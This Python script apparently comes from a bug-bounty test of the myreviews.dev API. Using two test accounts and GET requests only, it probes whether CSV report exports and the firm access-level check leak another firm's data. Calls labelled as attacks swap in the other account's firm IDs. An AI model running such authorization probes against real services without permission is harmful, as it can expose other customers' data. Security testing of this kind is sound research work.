#!/usr/bin/env python3
# step15_csv_access.py — Шаг 15, ветки 15.3 и 15.5 (ТОЛЬКО GET, ничего не меняем).
#
# 15.3  firm/get-data-csv?from&to&service&ids[]  — отчёт «по компаниям».
#       Отдельная ветка: в шаге 13 проверялся review/download-csv (скоупится по firm_id),
#       здесь параметр другой — МАССИВ ids[] (в UI это выбранные фирмы, firmIds prop).
#       Вопрос: сверяется ли каждый id с владельцем, или сервер верит массиву?
#       Impact при дыре: CSV с агрегатами по чужой фирме (кол-во отзывов, рейтинги, площадки).
#
# 15.5  firm/access?id&level=  — семантика level (view/edit/...).
#       В шаге 14 фиксировалось: level=edit на чужую фирму -> data:false.
#       Здесь проверяем остальные значения: нет ли уровня, который вернёт true на чужую
#       (расхождение модели доступа = кандидат).
#
# Все запросы — GET. Своя фирма ACC1 = 96978, ACC2 = 97071.
# Usage: python3 _tools/step15_csv_access.py

import json
import os
import sys
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
H_BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step15_csv_access.txt"
PAUSE = 2.0

F1 = 96978
F2 = 97071
F1_UUID = "ef33b14a-c1e5-4096-9214-1ab2d81c7845"
F2_UUID = "5ab0802f-c3a2-4a87-aade-116d32ada740"
FROM = "01.11.2026"
TO = "09.12.2026"
SERVICES = "1,2,3,4,5,6,7,8,10,12,13"


def load_env(path=".env"):
    if not os.path.exists(path):
        sys.exit("step15: .env не найден")
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


_log = open(OUT, "w", encoding="utf-8")


def log(*a):
    line = " ".join(str(x) for x in a)
    print(line)
    _log.write(line + "\n")
    _log.flush()


S = requests.Session()
S.headers.update({"X-Bug-Bounty": H_BB})


def get(token, path):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    r = S.get(f"{API}/{path}", headers=h, timeout=90)
    time.sleep(PAUSE)
    return r


def csv_probe(token, label, ids, extra=""):
    q = f"from={FROM}&to={TO}&service={SERVICES}"
    for i in ids:
        q += f"&ids[]={i}"
    r = get(token, f"firm/get-data-csv?{q}{extra}")
    ct = r.headers.get("content-type", "")
    cd = r.headers.get("content-disposition", "")
    body = r.content
    log(f"\n### {label}")
    log(f"    url: firm/get-data-csv?{q}{extra}")
    log(f"    http={r.status_code} bytes={len(body)} ct={ct!r} cd={cd!r}")
    if not body:
        log("    (пустой ответ)")
        return r
    if body[:1] in (b"{", b"["):
        log(f"    JSON: {body[:250]!r}")
        return r
    try:
        txt = body.decode("utf-8")
    except Exception:
        txt = body.decode("utf-8", errors="replace")
    lines = [l for l in txt.splitlines() if l.strip()]
    log(f"    строк={len(lines)}")
    for l in lines[:4]:
        log(f"    | {l[:200]}")
    # ищем признаки чужой фирмы
    for needle, tag in ((str(F2), "FIRM_ACC2"), ("AlxPv", "NAME_ACC2"),
                        (str(F1), "FIRM_ACC1"), ("Bug-Bounty", "NAME_ACC1")):
        if needle in txt:
            log(f"    !! содержит {tag} ({needle})")
    return r


def access_probe(token, label, fid, level):
    r = get(token, f"firm/access?id={fid}&level={level}")
    try:
        d = r.json()
        log(f"  {label:52s} level={level!r:12s} -> {r.status_code} "
            f"msg={str(d.get('message'))[:40]!r} data={d.get('data')!r}")
    except Exception:
        log(f"  {label:52s} level={level!r:12s} -> {r.status_code} {r.text[:120]!r}")
    return r


def main():
    load_env()
    T1 = os.environ.get("MR_ACC1_JWT")
    T2 = os.environ.get("MR_ACC2_JWT")
    if not T1 or not T2:
        sys.exit("step15: нет токенов")

    log("=== STEP15 / 15.3 + 15.5 (GET only) ===")
    log("старт:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))

    log("\n" + "=" * 70)
    log("15.3  firm/get-data-csv — скоупится ли массив ids[] по владельцу")
    log("=" * 70)
    csv_probe(T1, "C1 КОНТРОЛЬ: ACC1, ids[]=96978 (своя)", [F1])
    csv_probe(T1, "C2 КОНТРОЛЬ: ACC1, без ids[] (все свои)", [])
    csv_probe(T2, "C3 КОНТРОЛЬ: ACC2, ids[]=97071 (своя)", [F2])
    csv_probe(T1, "A1 АТАКА: ACC1, ids[]=97071 (ЧУЖАЯ ACC2)", [F2])
    csv_probe(T2, "A2 АТАКА: ACC2, ids[]=96978 (ЧУЖАЯ ACC1)", [F1])
    csv_probe(T1, "A3 АТАКА: ACC1, ids[]=96978+97071 (смешанный)", [F1, F2])
    csv_probe(T1, "A4 АТАКА: ACC1, ids[]=UUID чужой фирмы", [F2_UUID])
    csv_probe(None, "N1 без JWT, ids[]=96978", [F1])

    log("\n" + "=" * 70)
    log("15.5  firm/access?id&level= — семантика уровней")
    log("=" * 70)
    log("\n-- своя фирма 96978 (ACC1)")
    for lv in ("view", "edit", "admin", "owner", "delete", "manage", ""):
        access_probe(T1, "ACC1 -> своя 96978", F1, lv)
    log("\n-- чужая фирма 97071 (ACC2) глазами ACC1")
    for lv in ("view", "edit", "admin", "owner", "delete", "manage", ""):
        access_probe(T1, "ACC1 -> ЧУЖАЯ 97071", F2, lv)
    log("\n-- своя фирма ACC2 97071 глазами ACC2 (контроль с другой стороны)")
    for lv in ("view", "edit"):
        access_probe(T2, "ACC2 -> своя 97071", F2, lv)
    log("\n-- чужая 96978 глазами ACC2")
    for lv in ("view", "edit", "owner"):
        access_probe(T2, "ACC2 -> ЧУЖАЯ 96978", F1, lv)
    log("\n-- несуществующая фирма и без JWT")
    access_probe(T1, "ACC1 -> несуществующая 99999999", 99999999, "edit")
    r = get(None, f"firm/access?id={F1}&level=edit")
    log(f"  без JWT -> {r.status_code} {r.text[:120]!r}")

    log("\n### ИНТЕРПРЕТАЦИЯ")
    log("  A1/A2/A3/A4 = 403 или CSV без данных чужой фирмы -> скоупинг ids[] есть (закрыто)")
    log("  A* = CSV с агрегатами чужой фирмы               -> read-BOLA в отчёте (находка)")
    log("  access: true только на своей фирме              -> модель доступа ровная")
    log("  access: true на чужой при каком-то level        -> расхождение модели (кандидат)")
    log("=== END ===")


if __name__ == "__main__":
    main()
